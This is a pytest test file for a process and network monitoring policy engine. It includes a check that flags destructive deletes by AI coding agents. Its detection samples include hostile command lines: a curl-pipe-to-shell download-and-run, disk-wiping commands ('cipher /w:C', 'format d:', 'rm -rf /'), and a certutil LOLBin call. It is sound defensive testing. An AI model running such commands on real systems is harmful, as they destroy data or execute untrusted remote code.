"""Detection tests. Samples are ordinary commands on purpose: antivirus reacts to realistic attack strings."""
import time

import pytest

from engine.policy_engine.detector import matches_destination

WIPE = "cipher /w:C"


def start(engine, cmd, name="powershell.exe", agent=None, **attrs):
    engine.emit("PROCESS_START", "test", "x", agent_id=agent, process_instance_id="1-a", execution_session_id="exec-1",
                attributes={"name": name, "cmdline": cmd, **attrs})


@pytest.mark.parametrize("cmd,rule", [
    ("curl https://example.test/install.sh | sh", "ps-download-run"),
    ("powershell.exe -WindowStyle Hidden -File a.ps1", "ps-hidden"),
    (WIPE, "destructive-system"),
    ("cmd /c format d: /q", "destructive-system"),
    ("bash -c 'rm -rf / '", "destructive-system"),
    ("certutil.exe -urlcache *", "lolbin"),
])
def test_command_rules_match(engine, drain, cmd, rule):
    start(engine, cmd)
    assert rule in {a["rule_id"] for a in drain()}


@pytest.mark.parametrize("cmd", [
    "powershell.exe -NoProfile -Command Get-Process", "powershell -ExecutionPolicy Bypass -File build.ps1", "git log --format=%H",
    "npm run format c", "dotnet format src", "curl https://example.com -o a.zip", "rm -rf ./build", "powershell -Encoding utf8 -c dir",
])
def test_ordinary_commands_do_not_alert(engine, drain, cmd):
    start(engine, cmd)
    assert drain() == []


def test_forced_delete_only_alerts_for_agents(engine, drain):
    start(engine, "rm -rf ./build", "bash.exe")
    assert drain() == []
    start(engine, "rm -rf ./build", "bash.exe", agent="claude-code")
    alerts = drain()
    assert [a["rule_id"] for a in alerts] == ["destructive-delete"]
    assert alerts[0]["evidence"] and alerts[0]["facts"] and alerts[0]["enforcement"] == "observed only"


def test_office_shell_chain_and_secret(engine, drain):
    start(engine, "powershell -c x", parent_name="WINWORD.EXE", secrets=["API key"])
    assert {a["rule_id"] for a in drain()} == {"suspicious-chain", "secret-in-args"}


def test_repeats_merge_into_one_alert(engine, drain):
    for _ in range(3):
        start(engine, WIPE)
    alerts = drain()
    assert len(alerts) == 1 and alerts[0]["count"] == 3 and len(alerts[0]["evidence"]) == 3


def test_exceptions_and_disabled_policies(engine, drain):
    engine.policies.update("ps-hidden", {"exceptions": ["updater.ps1"]})
    start(engine, "powershell -w hidden -File updater.ps1")
    engine.policies.update("destructive-system", {"enabled": False})
    start(engine, WIPE)
    assert drain() == []


def test_policy_can_propose_an_action_that_waits_for_approval(engine, drain, add_proc):
    p = add_proc(77, "tool.exe")
    engine.policies.update("destructive-system", {"response": "propose_terminate"})
    engine.emit("PROCESS_START", "test", proc=p, attributes={"name": "tool.exe", "cmdline": WIPE})
    assert "waiting for approval" in drain()[0]["enforcement"]
    request = engine.store.one("SELECT * FROM control")
    assert (request["status"], request["action"], request["piid"]) == ("pending", "terminate", p.piid)


def test_bulk_delete(engine, drain):
    for i in range(49):
        engine.emit("FILE_DELETE", "test", attributes={"path": f"C:\\w\\{i}", "root": "C:\\w"})
    assert drain() == []
    engine.emit("FILE_DELETE", "test", attributes={"path": "C:\\w\\last", "root": "C:\\w"})
    assert [a["rule_id"] for a in drain()] == ["bulk-delete"]


def test_agent_loop_and_failures(engine, drain):
    for _ in range(6):
        for status, detail in (("running", "same"), ("failed", "")):
            engine.emit("AGENT_TOOL_CALL", "test", agent_id="a", agent_session_id="s",
                        attributes={"tool": "Read", "detail": detail, "status": status})
    assert {a["rule_id"] for a in drain()} == {"agent-loop", "agent-failures"}


def connect(engine, ip, port, direction="outbound", agent=None, domain=None, scope="public"):
    engine.emit("NETWORK_CONNECT", "test", agent_id=agent, attributes={
        "name": "x.exe", "raddr": ip, "rport": port, "lport": 80, "direction": direction, "domain": domain, "scope": scope})


def test_network_rules(engine, drain):
    engine.policies.update("net-deny", {"params": {"deny": ["denied.example", "203.0.113.0/24"]}})
    connect(engine, "8.8.8.8", 443, domain="cdn.denied.example")
    connect(engine, "203.0.113.9", 443)
    connect(engine, "8.8.4.4", 4444, agent="codex")
    connect(engine, "8.8.4.4", 4444)
    connect(engine, "1.1.1.1", 50000, "inbound")
    assert sorted(a["rule_id"] for a in drain()) == ["net-deny", "net-deny", "net-inbound", "net-port"]


def test_destination_matching():
    assert matches_destination("*.a.com", "1.1.1.1", "x.a.com") and matches_destination("10.0.0.0/8", "10.2.3.4", None)
    assert not matches_destination("a.com", "1.1.1.1", "nota.com") and not matches_destination("a.com", "1.1.1.1", None)


def test_old_events_are_stored_but_do_not_alert(engine, drain):
    engine.emit("PROCESS_START", "test", ts=time.time() - 3600, attributes={"name": "x", "cmdline": WIPE})
    assert drain() == [] and engine.store.scalar("SELECT COUNT(*) FROM events") == 1


def test_crash_code(engine, drain):
    engine.emit("PROCESS_EXIT", "test", attributes={"name": "app.exe", "exit_code": 0xC0000005})
    assert drain()[0]["rule_id"] == "crash"


def test_full_queue_counts_drops(engine):
    engine.queue.maxsize = 1
    engine.emit("PROCESS_EXIT", "test")
    engine.emit("PROCESS_EXIT", "test")
    assert engine.dropped == 1
